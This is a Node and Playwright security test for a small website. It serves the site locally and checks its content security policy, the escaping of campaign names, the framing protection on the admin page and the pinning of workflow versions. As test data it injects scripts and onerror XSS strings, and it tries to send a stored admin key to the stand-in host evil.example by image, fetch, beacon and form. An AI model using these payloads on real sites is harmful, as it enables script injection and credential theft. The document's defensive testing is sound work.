/**
 * Does the security still hold? It tries the attacks on a copy of the site on this computer, and uses the site the normal way.
 * Needs Node and Playwright:   node tools/security-test.js
 * Nothing leaves this computer: every other address is answered here.
 */
const { chromium } = require('playwright'), http = require('http'), fs = require('fs'), path = require('path');
const ROOT = path.join(__dirname, '..'), TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.svg': 'image/svg+xml', '.webp': 'image/webp', '.jpg': 'image/jpeg', '.png': 'image/png', '.woff2': 'font/woff2', '.mp4': 'video/mp4' };
const server = http.createServer((q, r) => {
  let p = path.normalize(path.join(ROOT, decodeURIComponent(q.url.split('?')[0])));
  if (q.url.startsWith('/trap')) { r.writeHead(200, { 'Content-Type': 'text/html' }); r.end('<iframe src="/admin/index.html" width="800" height="600"></iframe>'); return; }
  if (p.endsWith(path.sep)) p += 'index.html';
  if (!p.startsWith(ROOT) || !fs.existsSync(p) || fs.statSync(p).isDirectory()) { r.writeHead(404); r.end(); return; }
  r.writeHead(200, { 'Content-Type': TYPES[path.extname(p)] || 'application/octet-stream' }); fs.createReadStream(p).pipe(r);
});
let bad = 0;
const ok = (name, good, more = '') => { if (!good) bad++; console.log(good ? 'ok     ' : 'PROBLEM', name, more); };

(async () => {
  await new Promise(r => server.listen(0, '127.0.0.1', r));
  const HOME = `http://127.0.0.1:${server.address().port}/`, browser = await chromium.launch();
  const visit = async (url, options = {}, before) => {
    const c = await browser.newContext({ viewport: { width: 1280, height: 800 }, ...options }), p = await c.newPage();
    p.refused = []; p.errors = []; p.out = [];
    await p.addInitScript(() => { window.refused = []; document.addEventListener('securitypolicyviolation', e => window.refused.push(`${e.effectiveDirective} ${e.blockedURI} ${e.sourceFile}:${e.lineNumber}`)); });
    p.on('pageerror', e => p.errors.push(e.message));
    await c.route(u => !u.href.startsWith(HOME) && /^http/.test(u.protocol), r => { p.out.push(r.request().url()); return r.fulfill({ status: 200, headers: { 'Access-Control-Allow-Origin': '*' }, contentType: 'text/javascript', body: 'window.hacked = true' }); });
    await before?.(p);
    await p.goto(url); await p.waitForTimeout(1500);
    return p;
  };

  // 1. the main page runs and loads only its own files
  {
    const p = await visit(HOME);
    await p.evaluate(async () => {
      localStorage.setItem('cityboys-admin-key', 'secret');
      const add = (tag, props) => document.body.append(Object.assign(document.createElement(tag), props));
      add('script', { textContent: 'window.hacked = true' });
      add('script', { src: 'https://evil.example/a.js' });
      const d = document.createElement('div'); d.innerHTML = '<img src="nothing-here" onerror="window.hacked = true">'; document.body.append(d);
      add('img', { src: `https://evil.example/?k=${localStorage.getItem('cityboys-admin-key')}` });
      add('iframe', { src: 'https://evil.example/' });
      const f = document.createElement('form'); f.action = 'https://evil.example/'; f.target = '_blank'; document.body.append(f); f.submit();
      await fetch('https://evil.example/', { method: 'POST', body: 'secret' }).catch(() => {});
      navigator.sendBeacon('https://evil.example/', 'secret');
    });
    await p.waitForTimeout(800);
    ok('main page: foreign code does not run', !(await p.evaluate(() => window.hacked)));
    ok('main page: nothing is sent out', !p.out.length, p.out.join(' '));
    ok('main page: every try was refused', (await p.evaluate(() => window.refused.length)) >= 7);
  }
  // 2. and everything of its own still works
  for (const [name, options] of [['laptop', {}], ['phone', { viewport: { width: 393, height: 660 }, hasTouch: true, isMobile: true }]]) {
    const p = await visit(HOME, options, q => q.route('**/campaigns.js*', async r => { // the first campaign gets a film
      const t = fs.readFileSync(path.join(ROOT, 'assets/js/campaigns.js'), 'utf8'), at = t.indexOf('= [') + 2, list = JSON.parse(t.slice(at, t.lastIndexOf(']') + 1)), c = list.find(x => x.cover);
      c.name = 'A "name" <img src=x onerror="window.hacked=true">'; c.films = [{ id: 'f1', src: 'film.mp4', small: 'film.mp4', poster: c.cover, ratio: '9/16' }];
      await r.fulfill({ contentType: 'text/javascript', body: `${t.slice(0, at)}${JSON.stringify(list)};` });
    }));
    const key = k => p.keyboard.press(k), rest = ms => p.waitForTimeout(ms);
    await p.evaluate(() => scrollTo(0, 1e6)); await rest(1500);
    await p.click('.wk-info[style*="visible"] .btn'); await rest(1200);
    ok(`${name}: a campaign opens with its photos and film`, await p.evaluate(() => document.querySelector('dialog.cg').open && document.querySelector('.cg-film video') && [...document.querySelectorAll('.cg-photo img')].some(i => i.naturalWidth)));
    ok(`${name}: a name is text, never code`, await p.evaluate(() => !window.hacked && document.querySelector('.cg-film video').getAttribute('aria-label').includes('<img')));
    await p.evaluate(() => document.querySelector('.cg-photo').click()); await rest(700);
    ok(`${name}: one photo on its own`, await p.$eval('.cg-viewer img', i => i.naturalWidth > 0));
    await key('Escape'); await key('Escape'); await rest(600);
    await p.evaluate(() => document.querySelector('.hd [data-hit]').click()); await rest(900);
    await p.fill('.hit-form [name=name]', 'Test'); await p.fill('.hit-form [name=phone]', '+20 100 000 0000'); await p.fill('.hit-form [name=message]', 'Hello & "hi"');
    const gmail = p.context().waitForEvent('page', { timeout: 4000 }).catch(() => null);
    await p.click('.hit-send');
    ok(`${name}: the form opens Gmail`, !!(await gmail) && p.out.some(u => u.startsWith('https://mail.google.com/mail/') && u.includes(encodeURIComponent('Hello & "hi"'))));
    await p.bringToFront();
    await key('Escape'); await rest(600);
    await p.evaluate(() => document.querySelector('a[href="#contact"]').click()); await rest(2400);
    await p.reload(); await rest(1200);
    const refused = await p.evaluate(() => window.refused);
    ok(`${name}: nothing of our own is refused`, !refused.length && !p.errors.length, [...refused, ...p.errors].join(' | '));
  }
  {
    const p = await visit(HOME, {}, q => q.addInitScript(() => localStorage.setItem('cityboys-theme', 'night')));
    ok('night mode is there at once', (await p.getAttribute('html', 'data-theme')) === 'night');
  }
  // 3. the admin page stays empty inside another page, and opens on its own
  {
    const p = await visit(`${HOME}trap`), f = p.frames()[1];
    ok('admin page inside another page: empty', f.url().includes('/admin/') && !(await f.evaluate(() => document.body.children.length)));
    const q = await visit(`${HOME}admin/index.html`);
    ok('admin page on its own: the login is there', !!(await q.$('input[type=password]')) && !(await q.evaluate(() => window.refused.length)) && !q.errors.length, q.errors.join());
  }
  // 4. the film helper uses tools named by their exact version
  {
    const all = fs.readdirSync(path.join(ROOT, '.github/workflows')).flatMap(f => fs.readFileSync(path.join(ROOT, '.github/workflows', f), 'utf8').match(/uses:\s*\S+/g) || []);
    ok('film helper: exact versions only', all.length > 0 && all.every(u => /@[0-9a-f]{40}$/.test(u)), all.join(' '));
  }
  await browser.close(); server.close();
  console.log(bad ? `${bad} problem(s)` : 'All good');
  process.exit(bad ? 1 : 0);
})().catch(e => { console.error('The test itself stopped:', e.message); process.exit(1); });
